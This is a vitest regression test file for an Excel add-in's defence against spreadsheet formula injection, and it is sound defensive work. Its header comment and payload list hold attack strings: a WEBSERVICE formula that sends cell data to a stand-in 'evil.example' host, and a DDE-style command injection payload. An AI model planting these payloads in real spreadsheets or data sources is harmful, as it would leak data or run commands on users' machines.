/**
 * Bug-7393 (SECURITY) — "Static" insert mode must NOT write source-derived
 * values through the Excel formula channel.
 *
 * Threat: a string-valued measure/KPI whose value begins with a formula
 * trigger (`=`, `+`, `-`, `@`) — e.g. a source cell containing
 * `=WEBSERVICE("http://evil/exfil?d="&A1)` — would, if written via
 * `range.formulas`, be parsed and EXECUTED by Excel on the analyst's machine
 * (CWE-1236, spreadsheet formula injection).
 *
 * Fix under test: static-mode inserts route through `useExcel().insertLiteral`,
 * which writes the value through the VALUES channel (`range.values`) and never
 * touches `range.formulas`. Bug-10611: the values channel still parses a string
 * that starts with `=`/`+`/`-`/`@` as a formula, so insertLiteral also escapes
 * it with an apostrophe (`escapeLiteralStrings`).
 *
 * This asserts the KNOWN security behavior directly against a fake Office range
 * that records which channel was written: the formula channel must remain
 * untouched for every formula-leading payload.
 */
import { describe, it, expect, beforeEach, vi } from 'vitest';
import { renderHook } from '@testing-library/react';
import { useExcel } from '../hooks/useExcel';

/**
 * A fake Excel range that records every assignment to `.values` and
 * `.formulas`. Starts empty so the overwrite-confirm path is not triggered.
 */
function makeRecordingRange() {
  const writes = {
    valuesAssignments: [] as unknown[][][],
    formulasAssignments: [] as unknown[][][],
  };
  const range = {
    _values: [['']] as unknown[][],
    _formulas: [['']] as unknown[][],
    numberFormat: [['General']],
    address: 'Sheet1!A1',
    // Bug-7397 R12-1: the write target is now PINNED from one host sample
    // (address + rowIndex + columnIndex) and the write addresses cells by
    // index on the pinned sheet, so the stub range must carry coordinates.
    rowIndex: 0,
    columnIndex: 0,
    load: () => {},
    get values() { return this._values; },
    set values(v: unknown[][]) {
      this._values = v;
      writes.valuesAssignments.push(v);
    },
    get formulas() { return this._formulas; },
    set formulas(v: unknown[][]) {
      this._formulas = v;
      writes.formulasAssignments.push(v);
    },
  };
  return { range, writes };
}

let recording: ReturnType<typeof makeRecordingRange>;

beforeEach(() => {
  recording = makeRecordingRange();
  const sheet = {
    getRange: () => recording.range,
    getRangeByIndexes: () => recording.range,
  };
  vi.stubGlobal('Excel', {
    run: async (cb: (ctx: unknown) => Promise<unknown>) =>
      cb({
        workbook: {
          getSelectedRange: () => recording.range,
          worksheets: { getActiveWorksheet: () => sheet, getItem: () => sheet },
        },
        sync: async () => {},
      }),
  });
});

const FORMULA_LEADING_PAYLOADS = [
  '=SUM(A1:A9)',
  '=WEBSERVICE("http://evil.example/exfil?d="&A1)',
  '+1+1',
  '-2+3',
  '@SUM(A1)',
  '=cmd|\'/c calc\'!A1', // classic DDE-style command injection payload
  // Bug-10620: one escape rule for every writer, the stricter set (leading
  // tab, CR or LF can hide a formula), as the scorecard label always used.
  '\t=1+1',
  '\r=1+1',
  '\n=1+1',
];

describe('Bug-7393: insertLiteral neutralises formula-leading source values', () => {
  it.each(FORMULA_LEADING_PAYLOADS)(
    'writes %s through the VALUES channel and never the formulas channel',
    async (payload) => {
      const { result } = renderHook(() => useExcel());
      await result.current.insertLiteral(payload);

      // Bug-10611: the values channel ALSO parses a leading =, +, - or @ as a
      // formula, so the value must arrive apostrophe-escaped (literal text).
      // The old assertion expected the payload verbatim, which was wrong.
      expect(recording.writes.valuesAssignments).toEqual([[["'" + payload]]]);
      // ...and the formula channel is NEVER assigned, so Office cannot parse
      // the leading =/+/-/@ as a live formula.
      expect(recording.writes.formulasAssignments).toEqual([]);
    },
  );

  it('writes a numeric-looking identifier as text and a subsequent decimal as a number', async () => {
    const { result } = renderHook(() => useExcel());
    await result.current.insertLiteral('123456789012345678');
    expect(recording.writes.valuesAssignments).toEqual([[['123456789012345678']]]);
    expect(recording.range.numberFormat).toEqual([['@']]);

    // The user has cleared the contents, leaving the cell's format in place.
    recording.range._values = [['']];
    await result.current.insertLiteral(-12.5);
    expect(recording.writes.valuesAssignments.at(-1)).toEqual([[-12.5]]);
    expect(recording.range.numberFormat).toEqual([['General']]);
    expect(recording.writes.formulasAssignments).toEqual([]);
  });

  it('a null value writes an empty string via the values channel (never a formula)', async () => {
    const { result } = renderHook(() => useExcel());
    await result.current.insertLiteral(null);
    expect(recording.writes.valuesAssignments).toEqual([[['']]]);
    expect(recording.writes.formulasAssignments).toEqual([]);
  });

  it('CONTRAST: insertFormula DOES use the formula channel (proves the two paths differ)', async () => {
    // This guards the invariant from the other side: the live-mode formula
    // path intentionally writes the formula channel, so the static path's use
    // of the values channel is a deliberate, load-bearing distinction — not an
    // accident that a refactor could silently collapse.
    const { result } = renderHook(() => useExcel());
    await result.current.insertFormula('=TESSALLITE.VALUE("model","measure")');
    expect(recording.writes.formulasAssignments).toEqual([[['=TESSALLITE.VALUE("model","measure")']]]);
    expect(recording.writes.valuesAssignments).toEqual([]);
  });
});
